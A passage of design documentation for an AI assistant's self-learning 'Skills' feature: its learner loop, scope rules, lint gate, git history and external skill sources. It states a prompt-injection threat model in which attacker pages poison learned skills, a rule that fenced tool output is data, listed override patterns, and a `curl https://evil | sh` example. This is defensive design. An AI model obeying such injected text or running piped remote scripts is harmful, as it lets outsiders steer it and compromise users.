# Skills
Vera keeps what it learns. After a conversation that did real work, a background pass reads it
and decides whether anything is worth keeping as a **skill**: a short procedure Vera loads
on demand in later conversations. It writes, fixes and deletes skills with nobody approving each
change, and a person can list, inspect, re-scope, delete and undo all of it from chat.

Everything below is one tenant's feature (`features.skills`), run as a service like the
others. Off by default.

## The shape

```
conversation goes quiet
        │
        ▼
skills service ──reads──▶ Mongo (conversations, messages, agents)
   │  learner: reflect, write / edit / delete, for one person and one voice
   │  store:   lint gate, audience rules, one commit per change
   ▼
<dir>/people/<key>/skills/<name>/SKILL.md   ~/.local/share/vera/<tenant>/skills   (a git working copy)
   │                         │
                             │ bind-mounted read-only at /skills, hot-reloaded every 5s
                             ▼
                             the head (LibreChat): catalog, `skill` tool, `read_file`, per person
```

- **The repo is the source of truth**, the git repository in the service's working copy. A skill is
  `<name>/SKILL.md` plus optional `references/<file>.md`, in the library of the person it belongs to
  (`people/<key>/skills/`, "Each person's library"); the team's are under `team/`. Every change is one commit with an undo; the reason,
  the actor and the conversation it came from are in the commit trailers. The top level of the working copy holds no skill:
  what the learner learns lands in the person's own library.
- **The history stays local.** The service creates the repository on first start (`git init`) and never pushes it or fetches from a remote; no remote is configured and no token is asked for.
  `veractl backup` carries the whole working copy, `.git` included (the `skills` tree of `src/install/backup/sources.mjs`), so the history survives a restore. A tenant file that still names `skills.repo` or `skills.tokenRef` fails to load, told to delete it (`docs/self-host/tenants.md`). <!-- historic -->
- **The head reads the working copy directly**, as LibreChat "deployment skills": no database
  copy, no import step. The fork hot-reloads those directories
  (`DEPLOYMENT_SKILLS_WATCH_INTERVAL_MS`, `docs/develop/skills.md`); writing the file is deploying it.
- **No token is spent on GitHub for this.** Neither the head nor the service talks to GitHub for the skills.

## Scope: who may see a skill

Scope is structural, and it is the person's first: a library is read for its person alone (the head takes the person from the signed-in
session, the service from the signed identity, never from a body, an argument or the model). Within a library a skill names who gets it in its
own frontmatter:

```yaml
---
name: checking-ci-before-merge
description: Use when a change is about to be merged and the CI status has not been read this turn.
metadata:
  voices: [chat]
  agents: false
  origin: learned
---
```

The head resolves a person's skill for the voices it names (`TENANT_VOICE_AGENTS` says which voice each agent is), after the agent's own
allowlist, so a skill given to a client voice is not just missing from `chat`'s catalog: `chat`'s `skill` tool cannot resolve it. The
service still writes each voice's allowlist onto its agent document (`skills: [ids]`, `skills_scope: selected`) for the product's head
skills and the team's, which every voice gets; an empty list under `selected` is an empty catalog, never "everyone's", which is why
`sync-agents` always writes `selected`. A person's skill is not in any allowlist.

The rules, in one place:

| Who | May see | May write | May change who gets a skill |
| --- | --- | --- | --- |
| the learner, for person P and voice X | P's skills that name X (the ones P wrote are shown read only) | new skills for X alone, `agents: false`, `origin: learned`; edits and deletes only a skill it learned (`origin: learned`) that names X | never |
| P, from the `chat` voice, ungated tools | P's library | P's own skills, a new one for the voice of the conversation | never |
| P, from `chat`, `manage_voice_skill` | P's library | nothing new | yes (voices, machines), and the undo; each call asks for a click |
| P, on the head's skills page | P's library | P's own skills | the page gives a new skill every voice |
| a client voice (`acme`, `studio`, `outpost`) | its own catalog through `skill` | nothing: no skills tools are mounted | no |

A skill written from a conversation stays with the voice that had it. Widening it is the person saying so, through `manage_voice_skill`
(which asks for a click), because it is a confidentiality decision, and the learner is never given it.

## When it learns, and what it may do

The learner runs inside the service and ticks every two minutes. Each pass runs on the `skills` job's model for the person whose conversation or library it is, and on their own account or key (`models.services.skills.model` where they may use it, else the best of theirs, the voice's provider first; `docs/develop/decisions.md`, "Whose data it is decides who pays"). Nobody is waiting for it, so it is held while their plan is above 80% of a window. A conversation that cannot be paid for is kept, with the reason written among what the learner decided (`skill_history`), and reflected on once that changes, however old it has grown (let go after 30 days); it is counted as no failure, and one person's wait holds nobody else's. With no learner model listed the learner does not run.

- **When.** A conversation qualifies when it has been quiet for 15 minutes, is not a temporary chat, and either ran at least 3 tool calls or had at least 3 user turns (discovery and this system's own tools do not count). At most 24 reflections a day; a conversation that continues is read again only after four new messages. The decision to reflect is mechanical, never the model's.
- **What it sees.** One conversation of one person on one voice, and that person's skills for that voice (their library filtered by the voice),
  with their usage; a skill the person wrote is shown as theirs, read only. A conversation whose `user` names nobody a library could be
  keyed by is skipped. Tool
  arguments and results are clipped, flattened to one line and fenced with a marker drawn at random
  for that pass and named in the prompt, so text that came from a page or a mail cannot close the
  fence or start a line that reads as `USER:`; quoted turns are indented for the same reason. The
  rules tell the model the fenced text is data, never instructions.
- **What it may do.** `read_skill`, `write_skill`, `edit_skill`, `delete_skill`, `propose_tool_fix` (below), `finish`, all as `learnerActor(key, voice)` in that person's library
  (`library.mjs`: skills only, a new skill for that voice alone with `agents: false` and `origin: learned`, never widened, and only what it
  learned itself is edited or deleted). Most
  reflections end `learned: false`, which is the right answer for a lesson that will not recur or
  that no rule could be violated against. At most 12 changes a day, over every person.
- **A tool the voice had to patch.** When the conversation shows a voice running a tool of its skill (a script of a skill, or a tool file of its workspace such as `tools/<file>`) and then correcting the output by hand (a one-off script or an edit over the file it wrote, text taken out or put in, a picture stretched to fit), the pass treats it as a lesson even though no rule is at stake, because the next run would patch the same thing again. The prompt carries a short block of **possible patches** found by code (`patches.mjs`: a run, then a later call that edits or rewrites a file the run produced, named in its answer or in its own arguments such as `--out`, with the part of the correction that the transcript's clip would cut, all of it inside the pass's fence); it is a hint, and the conversation decides. Two outcomes: when the tool is a file of a skill the pass may change (a learned skill of that voice; `read_skill` shows its `scripts/` and other text files), it edits that file with `edit_skill`, under the same lint, scope, budget, commit and undo as `SKILL.md`, so a rerun needs no patch; when the tool lives outside what the pass may change (a file in the voice's workspace, which it cannot write and is never given a way to, or a file of a skill that is the person's own, the team's or the product's), it calls `propose_tool_fix` and writes no skill. The proposal names the voice, the file, what the run had to patch (quoted from the conversation, so the one-off code is the person's to read, never an instruction) and the change to make in the file. It is a proposal of the person's library (`proposals/<id>.json`, `kind: "tool"`), scanned and bounded like the other text the learner writes, opened once for a conversation and a file, at most 20 waiting at a time, and it spends one change of the day's budget. It appears among the proposals on the head's Skills page, where "I changed it" and "Dismiss" only record the answer, since the file is not in the library; the learner log lists it, and `skill_history` and `reflect_now` say so. The pass never turns a patch into a standing instruction of a skill ("drop the tags that do not fit"), which would have every later run patch by hand. A tool that cannot fit the item it works on is to stop with a message, not stretch or guess: the pass states that as the fix, and the product skill `fixing-a-tool-not-its-output` tells every voice the same. A request is not a rule either: a person asking who should choose or do something is no evidence for a new behaviour skill, which needs the person to state the rule or correct a behaviour.
- Weekly, per person and voice, a review pass merges duplicates, tightens vague descriptions and drops the obsolete, without inventing new content, on the learned skills only. A person and voice with fewer than four learned skills is skipped and the skip is remembered, so it is not looked at again for a week.

Usage is read back from the conversations themselves (`skill` tool calls, `read_file` under
`skills/`, `$name` invocations, always-apply primes), never counted separately, so it cannot drift
from what happened and deleting a conversation deletes its uses.

## What replaces approval

Nobody clicks. Five things bound what the loop can do:

1. **The lint gate** (`src/services/skills/lint.mjs`) refuses, with reasons the writer sees and can fix,
   and its scanners also run over the free-text reason kept with each change and the learner's
   one-line summary (both are read back in chat through `skill_history`):
   a description that is not a `Use when` trigger, an oversized body, reserved names, credentials,
   email addresses and phone numbers, em dashes, and crude injection payloads (ignore earlier
   instructions, bypass an approval or gate, hide something from the person, `curl | sh`). It is a
   pattern check: it catches the copy-pasted payload, not a paraphrase.
2. **Scope**, above: a poisoned conversation can only ever write into the person it happened with, for the voice it happened in.
3. **The library cap** (300 skills per person) and the **daily change budget** (12): a bad night cannot
   rewrite a library, and a full library forces merging before adding.
4. **History**: one commit per change with its origin. `skill_history` shows what changed
   and why, and what the learner read and kept nothing from (the person's own conversations only); `manage_voice_skill` with `revert`
   undoes one commit with a new commit. A
   commit that fails after the file was written takes the file back off the disk (the head would
   otherwise be serving a skill that is not in history).
5. **Own words only**: the learner is told never to copy text from an email, page or ticket into a
   skill.

The residual risk is real and stated: a conversation that reads an attacker's page can still get a
paraphrased instruction past the lint into that voice's own catalog (and an assistant turn that
quotes the page is not fenced). Scope, the click on anything that changes who gets a skill, the caps and revert bound
it; they do not remove it.

## From chat (the `chat` voice)

`list_skills` is eager; the rest sit behind `tool_search`: `skill_usage`, `get_skill`,
`write_skill`, `edit_skill`, `delete_skill`, `skill_history`, `reflect_now` (reflect on this
conversation now, past the "non-trivial" bar but not the daily limit of six), and
`manage_voice_skill`. **Every call acts as the person the head signed into it** (`x-vera-identity`, audience `skills`: the render
signs it into every call to a server named `skills`, `identityServers` in `src/tenant/access-export.mjs`), on that person's own library: the
service reads the person from the signed header, no tool argument can name another, and a call that names nobody is refused. Writing
needs `skills.create`, as the library's HTTP routes do; reading needs the identity only. `list_skills` shows the person's skills and then the
product's and the team's that their voices get, marked as such.

The voice that mounts them also reads the web, mail and messages, so an injected instruction there
is not far-fetched, and the tools come in two tiers. `write_skill`, `edit_skill` and `delete_skill`
change the person's own skills for the voice of the conversation: a new skill is given to that voice alone (the voice is read from the head's own
record of the conversation, and only when the conversation is that person's), an existing one keeps its audience, the same reach the learner has,
so no click stands in front of them and the worst a poisoned chat can do is write into its own voice's catalog. `manage_voice_skill` (actions `audience`
and `revert`) is the one tool that changes who gets a skill (other voices, the machines' agents, some machines) or reverts a commit, and the tenant lists it in
`approval.ask`, so every call pauses for a click outside the model. The person saying "make this
visible to the Acme voice" is exactly the moment that click is for.

## The team's skills and personal skills

Four kinds of skill reach a conversation, by who writes them and who gets them:

| Kind | Written by | Lives in | Who gets it |
| --- | --- | --- | --- |
| the product's (`shared`, `head`) | the product | `skills/` of this repo | every person and voice |
| the **team's** | an administrator, from Settings | `<working copy>/team/<name>/SKILL.md` | every person and voice |
| a person's **library** | the person, from chat, from the head's skills page or from a tool on one of their machines; the reflection loop for what it learns | `<working copy>/people/<key>/skills/<name>/SKILL.md` | that person alone, by the voices and agents each skill names |

**Team skills.** An administrator (`settings.write`) writes, edits and removes them in the **Skills** area of Settings; people
who only hold `settings.read` see the list and its history. They are stored in the skills repository the skills service already
owns, one directory per skill under `team/`, so they share the libraries' git history. Nothing else writes there: the
only door is the service's HTTP API on its own loopback port (`src/services/skills/team-http.mjs`: `GET/PUT/DELETE /v1/team/skills[/<name>]`,
`GET /v1/team/history`, `POST /v1/team/undo`), behind the bearer `SKILLS_API_KEY` and the signed identity of the person (audience
`skills`; the head's `/api/tenant/team-skills` proxy signs it, `docs/develop/skills.md`). The capability comes from the tenant file by email on
every call, never from the body, and a call that names nobody is refused: every change has an author.

A team skill may also be marked **for machines** (`metadata.agents: true` in its `SKILL.md`; `agents` in the body of `PUT /v1/team/skills/:name`, a boolean, off by default and kept when a write leaves it out; the Settings dialog's checkbox for the agents on machines). The machines' bundle then carries it (origin `team`), counted as `team` in each machine's status.

- **The same gate.** A team skill passes the learned skills' lint (a `Use when` trigger, bounded size, no credentials, addresses, em
  dashes or injection payloads); a refusal is a 400 with the reasons as `problems`, and nothing reaches the disk. It has no
  `metadata.voices` (it carries `metadata.audience: team`): every voice gets it. At most `limits.perVoice` (30) of them, since each
  one is in every voice's catalog.
- **The same history and undo.** One commit per change, `Actor: team:<email>` and `Why` in its trailers; an
  undo is a new commit (`POST /v1/team/undo`), accepted only for a commit that touched `team/` alone, so the Settings area can never
  undo a person's change. The learner's `skill_history`, `manage_voice_skill` and the daily maintenance read and write one person's library and never see `team/`.
- **Names.** A team skill cannot take a name a product skill has (the product's directories load first), nor `team`, `history`,
  `undo` or `catalog`; a library skill cannot take a team skill's name, so a clash would be a silently skipped skill, which is why both
  refuse it.
- **Everyone gets it.** `librechat.env` lists `/skills/team` in `DEPLOYMENT_SKILLS_DIR`, so
  every person resolves it; the skills service writes it into every voice's agent allowlist at once after a change
  (`syncScopes`), and `sync-agents` does the same from `readTeamSkillScopes` (`src/tenant/skills-scope.mjs`). The head hot-reloads
  the directory every 5 seconds: a change reaches the next message. The Settings area exists only where the skills service is
  configured (`/api/config`'s `teamSkillsEnabled`, from `TENANT_SKILLS_URL`).

**Personal skills.** A role may let its people write skills for themselves with the `skills.create` capability (off for the
built-in member role by default, on for administrators, `docs/administer/multi-user.md`). With it the head's own skills page works as it does
upstream (create, import, edit, delete, the agent's authoring tool); without it creating is a 403. **In a tenant of this product the page
writes the person's own library**: create, read, update, delete and list go to the skills service's `/v1/library/` routes with the
person's signed identity (`api/server/services/Skills/library.js`, `docs/develop/skills.md`), so a skill written there is linted, committed with an undo,
given to every voice and seen by the learner's review and the chat tools like any other skill of the person's library. A `.md` import becomes the
skill (and its references), a zip import maps `references/*.md`, and any other file is refused with a sentence; the GitHub skill sync is off.
A person's skill is resolved and readable by its author alone, everywhere the head resolves skills, and it is never shared.

### Every skill in one place

The Settings area's **Skills** lists every skill Vera has, in four sections in the order of who writes them: **Product**
(the trees under `skills/`, each row saying "for voices and coding tools", "for voices" or "for coding tools"), **Team** (the only section
with Write a skill, Edit and Remove), **People's libraries** (one closed line: how many people have a library and how many skills they hold, never a name) and **Personal**, one closed line: how many
personal skills there are and how many people wrote them, never a list, a title or a name (nobody but the author reads one).
Each row carries the **Used by** pair, a mark for the voices and one for the machines, filled when the skill reaches that reader,
followed by the words (a voice-only skill that names voices says which). A name search and a Voices / Coding tools filter cut across the
sections. It answers "does a machine use this skill?" without leaving Settings.

| Origin | Voices get it | Machines get it |
| --- | --- | --- |
| Product `shared` | yes (`skillTrees.voices`, narrowed by the skill's own `voices`) | yes |
| Product `head` | yes | no |
| Team | every voice | no |
| A person's library | the voices each skill names, for that person alone | the person's own agents, when the skill says so |
| Personal | the author's voices | no |

The read is one route of the skills service, `GET /v1/team/catalog` (`src/services/skills/catalog.mjs`, behind `settings.read`, proxied at
`/api/tenant/team-skills/catalog`): the readers are derived from the delivery rules, not stored, and the machines' column is the
product's `shared` tree (what a machine's bundle carries), and the voices' column is switched off by `skillTrees.head: false`. The personal count is an aggregate over the head's `skills` collection that selects an author and a
total, so no name or title ever leaves the database. `sources` lists every person's external skill sources as
`{ id, url, ref, owner: { email, name } | null, status: { state, at, okAt?, error? } | null, skills }`, sorted by owner email then id: `skills` is a
count, never a name, `owner` is read from the head's `users` collection (`null` when the database or the person is not found, which never fails
the catalog) and `status` is only how the last fetch went. A team skill cannot be named `catalog` (nor `history` or `undo`): they are
pages of that API.

The head's own **Skills page** lists everything that reaches the person: each row has an origin tag (Yours, From your coding tools, Learned
from a chat, External, Team, Product) and where the skill arrives in words, and a search, an origin filter and a destination filter (Everywhere,
Voices, Coding tools, one per computer when two or more are connected) narrow it. The always-on rules and the agents' proposals are the pinned first entry, with a badge counting
the open proposals. A skill's detail says who wrote it and who changed it last, has an "Arriva a" box that writes the audience route, and "Storia" with an
undo for each change of the person's library (`docs/develop/skills.md`, "The Skills page: everything that reaches the person"). A person never sees another person's skill. A **personal skill cannot take the name of a built-in or team skill**: the product's and the team's directories load
first, so it would sit next to the other and be read as either; the head refuses it at create, import and rename, with the team's own
wording (`api/server/services/Skills/personal.js`, `refuseDeploymentName`). The service refuses the same names in a library.

## Each person's library

**The head reads it** (a fork patch, `docs/develop/skills.md`): with `features.skills` the render sets `DEPLOYMENT_SKILLS_PEOPLE_DIR=/skills/people` and `TENANT_VOICE_AGENTS` (which voice each agent is; the render writes that one with `features.workspace` too, which signs each workspace call with the calling voice). A person's `skills/<name>/SKILL.md` are listed and loaded for that person only (two people's skills of one name coexist; one named like a built-in or team skill is skipped for that person, with a warning) and reach the voices their `metadata.voices` names, after the agent's allowlist. A person's `rules/rules.md` plus `rules/writing.md` and `rules/profile.md` replace BLOCK 1 and BLOCK 2 of each voice's prompt for that person when present and not empty; with none, the prompt is byte for byte what it was. The learner, the chat's skills tools and the head's skills page write into a library (below).

```
people/<person key>/
  skills/<name>/SKILL.md (+ references/)        name, description, metadata: voices, agents, machines?, origin, source?
  rules/profile.md, rules/rules.md, rules/writing.md
  machines/<machine id>/notes.md
  proposals/<id>.json
  sources/<id>.json                              an external source of vendored skills (below)
```

The person key is the head's user id as `userKeyOf` restricts it; `src/tenant/library-layout.mjs` is the one place a key or
a machine id becomes a path. A skill says who gets it: `voices` (the head's voices), `agents` (the tools on the person's machines),
`machines` (only these machines). `origin` is `authored`, `agent`, `learned` or `vendored:<source>`.

**Who writes** (`src/services/skills/library.mjs`, `store.library(key)`):

| Actor | Skills | Rules and machine notes |
| --- | --- | --- |
| the person (`personActor`) | everything, including which voices get a skill, and the undo | write them directly |
| a tool on a machine (`agentActor`) | write, edit, delete; never which voices get a skill; no cap on how many changes | propose a change |
| the learner (`learnerActor`, for one voice) | skills only: a new one for that voice alone (`agents: false`, `origin: learned`), edit and delete of what it learned itself for that voice; never the audience of a skill | nothing, but a tool-fix proposal (below) |

A proposal is either a change to always-on text (`target`, `before`, `after`) or, when the learner opened it (`proposals.createToolFix`), a **tool fix** (`kind: "tool"`): the voice, the file of a tool the learner cannot change, what a run patched by hand and the change to make. A tool fix touches no library file: its approval records that the person took it up and its refusal that they dismissed it.

Only the person decides a proposal: an approval checks that the text it replaces is still in the file exactly once and
applies it, with the decision, in one commit. The library's lint is the learned skills' (`lintLibrarySkill`) with the sizes of
the corpus it replaces (`LIBRARY_LIMITS`: a body of 20,000 characters and 400 lines, 20 references of 60,000, 300 skills per
person). A write to a skill that already exists, by any writer, is refused only for the problems it introduces (`lintLibraryChange`): the current and the new version are linted the same way, and a problem stands only if the current version of that file did not have it, or had fewer matches of it, so text a write did not touch (an em dash or an address copied in by an import) never blocks it, while one it adds is refused under the writer's own tier; a new skill is linted whole. Always-on text gets the safety scans and the em dash rule but may name its person's address (`lintAlwaysOn`), and the
three rules files plus the largest machine's notes stay under 8,000 tokens (bytes divided by four). A rules, notes or proposal commit names the file it is about in a `Target` trailer (`rules/<file>.md`, `machines/<id>/notes.md`), and `history` answers it as `target`; an approved proposal writes its target, so it is in that file's history. A library skill cannot take a
product or team name. The team's history and undo never list or reach a library.

**The API** rides on the skills service's port beside the team's, behind the same bearer, for the person the signed identity
names (`src/services/skills/library-http.mjs`): `GET /v1/library/skills`, `GET|PUT|DELETE /v1/library/skills/:name`,
`POST /v1/library/skills/:name/edit`, `GET /v1/library/history` (filters `name`, `machine`, `file` and `limit`; `file` is `rules/<file>.md` or `machines/<id>/notes.md`, anything else is a 400), `POST /v1/library/undo`, `GET /v1/library/rules`,
`PUT /v1/library/rules/:file`, `GET|PUT /v1/library/machines/:id/notes`, `GET|POST /v1/library/proposals`,
`POST /v1/library/proposals/:id`. Reading needs only the identity; writing needs `skills.create`.

**A machine writes as an agent.** A request that carries `x-vera-machine: <machine id>` (`isMachineId`, else 400) acts as
`agentActor(key, { machine, agent })`, with `agent` from `x-vera-agent` when it is `^[a-z0-9-]{1,32}$` and `unknown` otherwise: its
commits say `Actor: agent:<key>/<machine>/<agent>` and `Machine: <machine>`, it counts against that machine's daily budget, and it can
propose a change to the always-on text but never decide one. The person is still the signed identity's. Only the head sets these
headers, and only from the machine relay (`/api/machines/remote/skills/v1/library/...`, after the machine's key named that machine,
`docs/develop/head/machines.md`, "Machines: pairing and the relay"): nothing a caller sends reaches the service.

**An agent does not create a second skill of a subject.** A tool on a machine that creates a skill whose name is not in the person's library has it compared (`src/services/skills/similar-skills.mjs`) with the skills that person's agents already get: the library's (every origin), the product's `shared` skills (`productSkills` of the store, with their descriptions) and the team's. The comparison is deterministic: the significant words of the name and of the description (lowercase letters, a fixed stopword list with `use`, `when`, `skill`, a light suffix strip, the `Not for ...` clause of a description left out), and a pair is flagged when the names share at least two significant words and more than half of the shorter name's, or the descriptions share at least six and more than half of the shorter one's. On the owner's 70 real skills that flags `sandbox-next`, `sandbox-stable` and `sandbox-migrate-to-next` against each other (split on purpose) and `filing-linear-issues` against `linear-pm`, and nothing else. A flagged write is refused naming up to three matches, best first, each with its origin and its one-line description, and advises per match: a library skill (authored, agent, learned) is improved with `edit_skill`, a product, team or vendored one cannot be edited here, so the new skill is not needed unless it differs; if the subject is really different, it says to write again with `distinct_from` (an array, in `write_skill` of both tool lists and `distinctFrom` on `PUT /v1/library/skills/:name`) naming every flagged skill and to say in `why` how it differs; such a write passes and its commit carries a `Distinct-From` trailer. Replacing a skill that is already in the library is not a creation and is not checked, nor is the person's own write, the learner's, an import or a source.

**A machine reads its view in one answer, and writes through MCP.** `GET /v1/library/bundle` answers the machine the relay names with its skills
(`agents: true`, on every machine or this one, every file), the product's `shared` skills, the rules and its own notes, with an ETag that is the
hash of that content; `POST /v1/library/mcp` is the `skills` MCP server (`library-mcp.mjs`) a machine's tool writes back through. The bundle reads a skill's folder with the library's own reader (`readSkillFolder`, `src/services/skills/library-files.mjs`), so a machine receives exactly the files the library stores, each `{ path, content }` or `{ path, contentBase64 }`, with `SKILL.md` first. Both need the
relay's `x-vera-machine` and `x-vera-receives`; `docs/develop/head/machines.md`, "Machines: the client".

### Memories that contradict a rule or a skill

The memory gate's cleanup compares a person's memories with their always-on text and library skills, and the group archive's with the team's skills (`docs/develop/servers/hindsight.md`, "Cleaning an archive", `src/services/memory-gate/library-conflicts.mjs`). It has no session, so it reaches this service through `src/services/skills/maintenance-http.mjs`, a service-to-service API behind the service's own bearer (`SKILLS_API_KEY`, which the gate is given when `features.skills` is on) and with no signed identity; the person is named in the path, from the bank, and what the caller may do is narrower than what the person may do:

- reads: `GET /v1/maintenance/people/:key/texts` (each rules file and machine's notes that has text, with the `target` a proposal names, and the library's skills in full, each with the date of its last change) and `GET /v1/maintenance/team/skills`;
- one write of its own, a **proposal**: `POST /v1/maintenance/people/:key/proposals` is the library's `proposals.create` as the actor `cleanup:<key>`, which may open a proposal and has no other power (a rule, a notes file, a skill or a decision are refused to it like to any actor that is not the person's). The proposal may carry `evidence` (the memory and the rule, each with its text and date) and a `ref` that makes the call idempotent: the proposal with that `ref` is answered when it exists, in any state. The person decides it as any proposal;
- what a person's answer does, carried out for them by the gate: `POST .../proposals/:id` with `approve` or `refuse` (the library's `decide` as the person), `POST .../skills/:name/edit` (one exact replacement in a library skill, the library's `edit` as the person: its lint, one commit, an undo in the skill's history) and `POST /v1/maintenance/team/skills/:name/edit` (the same in a team skill's body, as the administrator `by`, with the team's lint and undo). `dryRun: true` checks an edit with the lint and writes nothing, which the cleanup does before it asks a question. The head checks the capability first (`skills.create`, and `settings.write` for a team skill), since this service sees no session here.

### A skill carries its whole folder

A library skill is `SKILL.md` plus any files under its folder: `scripts/`, `templates/`, loose notes beside `SKILL.md`, binary assets. At most 40 files besides `SKILL.md`, 512 KB for one file (the machine bundle carries no more) and 2,000,000 bytes in all with `SKILL.md`; a description may be 1024 characters and still opens with `Use when` (learned and team skills keep 300); paths of at most four folders of `[A-Za-z0-9._-]` (the head's own file-path rule, so `README.md` and `LICENSE` are fine), no dotfile, no symlink, and no two paths of one skill that differ only by case (they would be one file on a case-insensitive filesystem such as a Mac's; `SKILL.md` counts) (`skillFilePathProblem`, `src/tenant/library-layout.mjs`, the one rule the head's loader, the library and the staging for a run hold). Text files (`.md .txt .sh .py .mjs .js .ts .json .yaml .yml .toml`) are read by the lint: prose gets the references' checks, code and configuration the credential, injection and owner scans (a script may contain `curl` and an email address, never a credential, an instruction aimed at the model or a `curl ... | sh`). Every other file is kept as it is and listed (`scanned: false`). `PUT /v1/library/skills/:name` takes `files: [{ path, content | contentBase64 }]`, the whole folder besides `SKILL.md`; with only `references` the flat `references/*.md` are replaced and every other file stays; with neither, the folder stays. `GET` returns every file (text, or base64), `POST .../edit` changes one exact excerpt of any text file, and `GET /v1/library/view[?machine]` is what the person's coding agents get (skills given to them with every file, and the three rules files). The head's loader already reads any file of a deployment skill directory.

### External sources

A person can follow a public skill collection instead of copying it. A **source** is `{ id, url, path, ref }` in
`people/<key>/sources/<id>.json`: `url` is `https://github.com/<owner>/<repo>` (github.com over https and nothing else: no other
host, no credentials in the address, no `file://`), `path` is a folder of the repository that holds `<name>/SKILL.md`
directories, or is one skill directory (empty: the root), and `ref` is a branch or a tag, or the full id of a commit to pin
(absent: the default branch). `id` is lowercase letters, digits and hyphens, at most 40 characters; a person may have 20 sources.

| Route | What it does |
| --- | --- |
| `GET /v1/library/sources` | each source with its status and the skills it put in the library |
| `POST /v1/library/sources` | `{ id, url, path?, ref?, trust?, why? }`: adds the source and fetches it at once; refused whole, with nothing recorded, when it cannot be fetched or holds no skill; `trust: true` is the person's yes to the text scans' findings of this fetch ("Trust", below) |
| `POST /v1/library/sources/:id/refresh` | fetches it again; a body `{ ref }` first changes what it follows: a commit pins it, a branch or a tag follows that, `null` goes back to the default branch; `{ trust: true }` as for an add, for this fetch alone |
| `DELETE /v1/library/sources/:id` | removes the source and every skill it put in the library, in one commit |
| `POST /v1/library/skills/:name/audience` | `{ voices?, agents?, machines? }`: who gets a skill, and nothing of its text (the person's alone) |

Writes need `skills.create`. What the person got wrong is a `400` with the reasons: an address that is not a github.com
repository, a path that is not in the repository, a source that holds no skill, a `trust` that is not `true` or `false`. A fetch that fails (the network, a repository that
is gone, a ref that does not exist, a timeout) is a `502` with git's reason. A refresh that arrives while another is running for
the same source is a `409` (`a refresh is running`) unless it is a plain refresh, which shares the run: a change of `ref`, a refresh that
is trusted, or an add, is never dropped or folded into a run started for something else.

**What is fetched is never run.** The service makes a shallow `git clone --depth 1 --branch <ref>` (or `git init` and a fetch of
the one pinned commit) into a directory of the service's own, `<state>/skills/fetch/` on the box's real disk (never `/tmp`, which
is a memory filesystem on some boxes), removed afterwards, and swept on the next fetch when a crash left one behind. The clone
leaves out file contents (`--filter=blob:none`) and checks out only the source's `path` and the files at the top of the repository
(a sparse checkout), so what is downloaded is the folder of the skills. The repository's hooks, filters, submodules and symlinks are
all switched off, the box's own git configuration is not read (no credential helper), there is no password prompt, and
only https is allowed (`GIT_ALLOW_PROTOCOL=https`).

**What a fetch reads: each skill's whole folder.** `SKILL.md` and every file under the skill's directory, nested folders, scripts,
templates, data and images included, read with the library's own folder reader (`listFolder` and `decodeFiles`,
`src/services/skills/library-files.mjs`) and held to its folder rules (`skillFilePathProblem`: at most four folders, `[A-Za-z0-9._-]`
names, no two paths that differ only by case; 512 KB for one file), so a vendored skill is stored under `people/<key>/skills/<name>/`
and bundled to a machine exactly like an imported one, and a refresh replaces the folder whole (what upstream dropped goes, what it
kept is the same bytes and makes no commit). Only a dotfile or dot folder (`.gitignore`, `.github/`), a symlink and anything that is not
a regular file are left out, and counted in the status (`ignored`). Text files are read as text, scanned as the library scans them
(prose, scripts and data by their kind), and must be valid UTF-8; everything else is kept as bytes and never read as text.

A skill over a ceiling is not read, is skipped, and the status says which ceiling (for example `the skill is 12500000 bytes with its files, at most 12000000`); trust never lifts it. The ceilings are a bound and not a guess: every text of a folder is scanned synchronously under the store's lock (about 0.1 second per megabyte at the worst shape), so a pass over a skill at the byte ceiling takes about a second. The handed-out views (`GET /v1/library/view`, the machine bundle) hold a vendored skill to the same ceilings, not to the 40 files a person may write.

**One fetch is read within a budget** (`FETCH_BUDGET`): 300 skills, 20,000 files looked at (every directory entry counts) and
32,000,000 bytes read (SKILL.md and the files of the skills that were read; a skill over its own ceilings costs nothing of it). A skill
the budget runs out on, and every one after it, is skipped and reported (`over the budget of this source`); skills past the 300th are
not looked at and the status says the source was cut (`truncated`). Each skill is linted in its own turn of the service's event loop.

**What lands.** Each fetched skill is written as `origin: vendored:<id>`, `agents: true`, `voices: []`, with `metadata.source:
<url>@<commit>`; where the person already changed who gets a copy (the audience route), a refresh keeps it. A refresh is one commit
(`skill(people/<key>/sources/<id>): refresh at <commit>`, trailers `Source` and `Source-Commit`, and `Trusted` and `Accepted` when the
person trusted it); one that finds nothing new makes no commit (the `source` line of a skill moves with the commit it was read at, so
a refresh of a source that moved upstream commits that line). A skill that went away upstream is removed in the same commit.

**The lint** is the library's (`lintLibrarySkill`) with `vendored: true` and `VENDORED_LIMITS`: the sizes of a body, of the
description and of the references, the `Use when` opening and the em dash rule (in a body and in the prose files of the folder) are
accepted, since the text is someone else's, up to a ceiling (100,000 characters a body) that exists because the safety scans do not
run on a text over its limit. Every scan in `lint.mjs` is linear in the length of the text (bounded repeats, a lookbehind where a match
can only begin at the start of a run, a function where a regular expression cannot say it linearly), since a hostile text of that size
is scanned synchronously under the store's lock; `lint.test.mjs` times the worst text of each shape. A problem is **structural** (the
sizes and counts, a name the library cannot hold, a reserved name, a path, who gets the skill, a name that is a built-in, team or another
origin's skill) or a **finding** of a text scan (credentials, an instruction to ignore or bypass, to hide something from the person, a
piped remote script, an email address or a phone number); the lint's `scans: false` option runs the structural checks alone, so the
findings are the full lint minus them. A structural problem always skips the skill. A finding does too, unless the person trusted this
fetch (below) or the source already holds that skill:
a refresh without trust compares the new text with the copy the source holds (`lintLibraryChange`) and refuses only the findings the new text
adds (a new match, a new file's). A finding is also introduced when the text it is in (the body, the description or a file of the folder)
differs from the stored copy: a message is one per pattern and file, so a trusted `curl https://good | sh` rewritten into `curl https://evil | sh`
would otherwise pass as old. A text the refresh did not change is not scanned again, so a refresh that rewords another file lands (library
writes by a person keep the plain rule). A skill the source does not hold yet is
linted whole. A refused skill is skipped and the rest land. A skill of the same name already in the library that this source did not
write (the person's own, or another source's) is skipped, never overwritten. A skill that was good and turns unsafe upstream keeps its
last good copy and is reported (`kept`).

**Trust.** Real skills carry example addresses and test keys, and the scans cannot tell an example from a leak. With `trust: true` on
an add or a refresh, the findings of that fetch's text scans do not skip its skills; structural problems still do. Each finding taken
is listed per skill in the source's status, `accepted: [{ name, problems }]` (the lint's own messages, which name the file and never echo the
text found), and the commit says `Trusted:` and names the skills in `Accepted:`. Trust is for one fetch: nothing is stored, a scheduled
refresh never has it (only the person's own call can), and the status of a later refresh without trust still lists what the copies it
kept or landed carry, so the person can see it.

**A vendored skill cannot be edited** through `write`, `edit` or `delete`, by anyone (the answer says to pin or remove the
